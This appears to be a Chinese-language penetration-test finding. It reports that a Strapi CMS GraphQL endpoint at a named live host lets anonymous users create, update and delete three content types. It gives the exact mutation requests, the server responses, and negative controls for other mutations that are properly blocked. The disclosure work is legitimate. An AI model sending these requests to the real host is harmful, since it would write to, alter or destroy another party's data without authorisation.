# Strapi GraphQL newMedia/pTemplate/uiObject 无鉴权 CRUD

## 结论
Strapi CMS（v3.0.0-beta.18.7）GraphQL 端点上，内容类型 `newMedia`、`pTemplate`、`uiObject` 的 create/update/delete mutation **完全无鉴权**，匿名请求即可任意写入、篡改、删除 CMS 数据。同端点其余 mutation（createUser/updateUser/deleteUser/createRole/updateRole/createBigdataObject/createPContent/createPipLog/createPCategory/upload）全部返回 403 Forbidden（permissions.js:117），仅此三个内容类型漏配权限。

## 入口
`https://api-project.itheima.net/graphql`（223.5.179.239 WAF 后）

## 前置条件
- 无需任何账号 / 登录态 / 有效 token
- 需 `--noproxy '*'` 直连（平台出口代理会干扰）

## 请求与判据（curl）

### create 三型
```
POST /graphql
Content-Type: application/json

{"query":"mutation { createNewMedia(input:{data:{ObjectName:\"sectest_probe_nm\"}}){ newMedia{id ObjectName} } }"}
```
→ 200 `{"data":{"createNewMedia":{"newMedia":{"id":"10","ObjectName":"sectest_probe_nm"}}}}`

```
{"query":"mutation { createPTemplate(input:{data:{code:\"sectest_probe_tpl\"}}){ pTemplate{id code} } }"}
```
→ 200 id=110

```
{"query":"mutation { createUiObject(input:{data:{title:\"sectest_probe_ui\"}}){ uiObject{id title} } }"}
```
→ 200 id=27

### update 三型（无鉴权可改）
```
{"query":"mutation { updateNewMedia(input:{where:{id:10},data:{ObjectName:\"sectest_probe_nm2\"}}){ newMedia{id ObjectName} } }"}
```
→ 200，ObjectName 变为 sectest_probe_nm2（pTemplate/updateUiObject 同理）

### delete 三型（无鉴权可删）
```
{"query":"mutation { deleteNewMedia(input:{where:{id:10}}){ newMedia{id} } }"}
```
→ 200 `{"data":{"deleteNewMedia":{"newMedia":{"id":"10"}}}}`

## 阴性对照（已证否）
createUser / updateUser / deleteUser / createRole / updateRole / createBigdataObject / createPContent / createPipLog / createPCategory → 全部 403 Forbidden（permissions.js:117）。upload（REST /upload 与 GraphQL upload）亦 403。说明仅 newMedia/pTemplate/uiObject 三型漏配权限。

## 验证证据
2026-11-14 task#14 ARTEX 执行机 curl --noproxy '*' 直连 https://api-project.itheima.net/graphql（223.5.179.239 WAF）实测，全程无鉴权头，create/update/delete 三型均 200 成功写入/篡改/删除（探针记录 id 10/110/27 已清理）。